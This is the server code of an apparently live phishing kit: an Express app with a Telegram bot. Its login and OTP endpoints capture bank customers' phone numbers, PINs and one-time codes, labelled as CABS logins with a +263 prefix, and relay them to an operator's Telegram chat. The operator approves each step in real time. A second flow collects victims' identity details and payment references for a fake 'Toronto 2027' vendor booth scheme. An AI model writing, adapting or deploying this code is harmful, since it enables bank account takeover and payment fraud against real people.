const express = require('express');
const path = require('path');
const { Telegraf } = require('telegraf');
const https = require('https');
require('dotenv').config({ path: path.join(__dirname, '..', '..', '.env') });

// ==========================================
// 1. DATABASE (In-Memory)
// ==========================================
const db = new Map();
const paymentStatuses = new Map();

function getRequest(id) { return db.get(id) || { status: 'none', step: 0 }; }
function updateStatus(id, status, step) {
  db.set(id, { status: status, step: step });
  console.log(`[DB UPDATE] ID: ${id} -> Status: ${status}, Step: ${step}`);
}

// ==========================================
// 2. TELEGRAM SETUP
// ==========================================
const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const esc = (str) => String(str).replace(/[&<>"']/g, (m) => ({'&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;'}[m]));

const sendTelegramMessage = async (text, extra = {}) => {
  try {
    return await bot.telegram.sendMessage(process.env.TELEGRAM_CHAT_ID, text, { parse_mode: 'HTML', ...extra });
  } catch (error) {
    console.error('\n❌ TELEGRAM ERROR:', error.message);
    throw error;
  }
};

// ==========================================
// 3. EXPRESS SERVER
// ==========================================
const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, '..', '..', 'public')));

// API: Public config (payment emails, etc.)
app.get('/api/config', (req, res) => {
  res.json({
    paymentEmailAuto: process.env.PAYMENT_EMAIL_AUTO || '',
    paymentEmailManual: process.env.PAYMENT_EMAIL_MANUAL || ''
  });
});

// API: Submit Login Details
app.post('/api/login', async (req, res) => {
  const { requestId, phone, pin } = req.body;
  updateStatus(requestId, 'pending_login', 1);

  const message = `
🔐 <b>CABS Login Attempt</b>
🆔 ID: <code>${requestId}</code>

📱 <b>Phone:</b> +263 ${esc(phone)}
🔑 <b>PIN:</b> <code>${esc(pin)}</code>

<i>Please verify these credentials to send OTP.</i>
  `;

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve Login', callback_data: 'LOGIN_OK|' + requestId },
      { text: '❌ Reject Login', callback_data: 'LOGIN_FAIL|' + requestId }
    ]]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Submit OTP
app.post('/api/otp', async (req, res) => {
  const { requestId, otp } = req.body;

  const message = `
🔢 <b>OTP Verification</b>
🆔 ID: <code>${requestId}</code>

<b>OTP Entered:</b> <code>${esc(otp)}</code>

<i>Is this OTP correct?</i>
  `;

  const keyboard = {
    inline_keyboard: [
      [{ text: '✅ Correct PIN & OTP', callback_data: 'OTP_OK|' + requestId }],
      [{ text: '❌ Wrong PIN', callback_data: 'OTP_WRONG_PIN|' + requestId }],
      [{ text: '❌ Wrong OTP', callback_data: 'OTP_WRONG_OTP|' + requestId }]
    ]
  };

  try {
    await sendTelegramMessage(message, { reply_markup: keyboard });
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: 'Failed' });
  }
});

// API: Poll Status
app.get('/api/status/:requestId', (req, res) => {
  res.json(getRequest(req.params.requestId));
});

// ---------- NEW VENDOR APPLICATION ----------
app.post('/api/application', async (req, res) => {
  try {
    const { applicant, business, booth, payment } = req.body || {};
    if (!applicant || !business || !booth) {
      return res.status(400).json({ error: 'Missing application data' });
    }

    const mult = booth.multiplier || 1;
    const finalPrice = booth.package?.price || 0;
    const basePrice = booth.package?.basePrice || finalPrice;

    const text = `🏛 <b>NEW TORONTO 2027 VENDOR APPLICATION</b>

<b>Applicant Information</b>
Name: ${applicant.fullName || '—'}
Company: ${applicant.companyName || '—'}
Business Registration: ${applicant.regNumber || '—'}
Email: ${applicant.email || '—'}
Phone: ${applicant.phone || '—'}
Address: ${applicant.address || '—'}

<b>Business Information</b>
Category: ${business.category || '—'}
Description: ${business.description || '—'}
Previous Experience: ${business.experience || '—'}

<b>Booth Selection</b>
Package: ${booth.package?.size || '—'}
Description: ${booth.package?.desc || '—'}
Base Booth Fee: CAD $${Number(basePrice).toLocaleString()}
Participation Period: ${booth.period || '—'}
Pricing Factor: ${mult === 1.5 ? '×1.5 — Full Residency' : '×' + mult}
Final Booth Fee: CAD $${Number(finalPrice).toLocaleString()}
Electrical Power: ${booth.power || '—'}

<b>Payment Stage</b>
Method: ${payment?.method || 'Not selected yet'}
Status: ${payment?.status || 'Pending'}`;

    await sendTelegramMessage(text);
    res.json({ success: true });
  } catch (err) {
    console.error('TELEGRAM ERROR (application):', err);
    res.status(500).json({ error: 'Failed to send application to Telegram' });
  }
});

// ---------- SUBMIT PAYMENT FOR VERIFICATION ----------
app.post('/api/payment-confirm', async (req, res) => {
  try {
    const { requestId, applicant, booth, payment } = req.body || {};
    if (!requestId) {
      return res.status(400).json({ error: 'Missing requestId' });
    }

    paymentStatuses.set(requestId, 'pending');

    const paid = booth?.package?.price || 0;
    const mult = booth?.multiplier || 1;

    const text = `💳 <b>TORONTO 2027 PAYMENT VERIFICATION</b>

<b>Applicant</b>
Name: ${applicant?.fullName || '—'}
Company: ${applicant?.companyName || '—'}
Email: ${applicant?.email || '—'}
Phone: ${applicant?.phone || '—'}

<b>Booth</b>
Package: ${booth?.package?.size || '—'}
Participation: ${booth?.period || '—'}
Pricing Factor: ${mult === 1.5 ? '×1.5 — Full Residency' : '×' + mult}
Amount Payable: CAD $${Number(paid).toLocaleString()}

<b>Payment</b>
Method: ${payment?.method || '—'}
Sender Name: ${payment?.sender || '—'}
Security Answer / Reference: ${payment?.reference || '—'}

<b>Request ID:</b> <code>${requestId}</code>`;

    const keyboard = {
      inline_keyboard: [[
        { text: '✅ Approve Payment', callback_data: `approve_payment|${requestId}` },
        { text: '❌ Reject Payment', callback_data: `reject_payment|${requestId}` }
      ]]
    };

    await sendTelegramMessage(text, { reply_markup: keyboard });
    res.json({ success: true, status: 'pending' });
  } catch (err) {
    console.error('TELEGRAM ERROR (payment-confirm):', err);
    res.status(500).json({ error: 'Failed to send payment for verification' });
  }
});

// ---------- CHECK PAYMENT STATUS ----------
app.get('/api/payment-status/:requestId', (req, res) => {
  const status = paymentStatuses.get(req.params.requestId) || 'pending';
  res.json({ status });
});

// ==========================================
// 4. BOT CALLBACK HANDLER
// ==========================================
bot.on('callback_query', async (ctx) => {
  const data = ctx.callbackQuery.data;
  if (!data || !data.includes('|')) return;

  const [action, requestId] = data.split('|');

  try {
    await ctx.answerCbQuery('Processing...');
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });

    let statusText = '';
    if (action === 'LOGIN_OK') { updateStatus(requestId, 'login_approved', 2); statusText = '✅ LOGIN APPROVED'; }
    else if (action === 'LOGIN_FAIL') { updateStatus(requestId, 'login_rejected', 1); statusText = '❌ LOGIN REJECTED'; }
    else if (action === 'OTP_OK') { updateStatus(requestId, 'success', 3); statusText = '✅ OTP VERIFIED'; }
    else if (action === 'OTP_WRONG_PIN') { updateStatus(requestId, 'wrong_pin', 1); statusText = '❌ Wrong PIN'; }
    else if (action === 'OTP_WRONG_OTP') { updateStatus(requestId, 'wrong_otp', 2); statusText = '❌ Wrong OTP'; }
    else if (action === 'approve_payment') { paymentStatuses.set(requestId, 'approved'); statusText = '✅ PAYMENT APPROVED'; }
    else if (action === 'reject_payment') { paymentStatuses.set(requestId, 'rejected'); statusText = '❌ PAYMENT REJECTED'; }

    if (statusText) {
      await ctx.editMessageText(
        (ctx.callbackQuery.message.text || '') + '\n\n<b>Status: ' + statusText + '</b>',
        { parse_mode: 'HTML' }
      );
    }
  } catch (error) {
    console.error('Error handling callback:', error);
  }
});

// ==========================================
// 5. STARTUP (WITH AUTO-RETRY)
// ==========================================
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`✅ Web server running at http://localhost:${PORT}`);
});

let retries = 0;
const maxRetries = 5;

async function startBot() {
  console.log(`⏳ Connecting to Telegram (Attempt ${retries + 1})...`);
  const agent = new https.Agent({ keepAlive: true });

  try {
    const me = await bot.telegram.getMe();
    console.log(`🤖 Bot identity: @${me.username} (${me.first_name})`);

    bot.launch({
      dropPendingUpdates: true,
      telegram: { agent: agent }
    }).catch((err) => {
      console.error('❌ bot.launch() error:', err && err.message ? err.message : err);
    });

    console.log('✅ Telegram Bot successfully connected and polling!');
  } catch (err) {
    console.error('❌ Connection failed:', err.message);
    retries++;
    if (retries < maxRetries) {
      console.log('🔄 Retrying in 3 seconds...');
      setTimeout(startBot, 3000);
    } else {
      console.error('❌ Max retries reached. Check your internet and restart the app.');
    }
  }
}

setTimeout(startBot, 1000);

// ==========================================
// 6. SELF-PING / KEEP-ALIVE
// ==========================================
const SELF_URL = process.env.RENDER_EXTERNAL_URL || process.env.SELF_PING_URL;

if (SELF_URL) {
  setInterval(async () => {
    try {
      const res = await fetch(SELF_URL);
      console.log(`⏰ Self-ping to ${SELF_URL} → Status: ${res.status}`);
    } catch (e) {
      console.error(`⚠️ Self-ping failed: ${e.message}`);
    }
  }, 240000);
  console.log(`🔄 Self-pinger activated for: ${SELF_URL}`);
} else {
  console.log(`ℹ️ SELF_URL not set. Self-pinger disabled (local mode).`);
}

process.once('SIGINT', () => { try { bot.stop('SIGINT'); } catch(e) {} process.exit(0); });
process.once('SIGTERM', () => { try { bot.stop('SIGTERM'); } catch(e) {} process.exit(0); });

// Safety nets so a silent crash prints the real error
process.on('unhandledRejection', (reason) => {
  console.error('❌ Unhandled rejection:', reason);
});
process.on('uncaughtException', (err) => {
  console.error('❌ Uncaught exception:', err);
});

module.exports = app;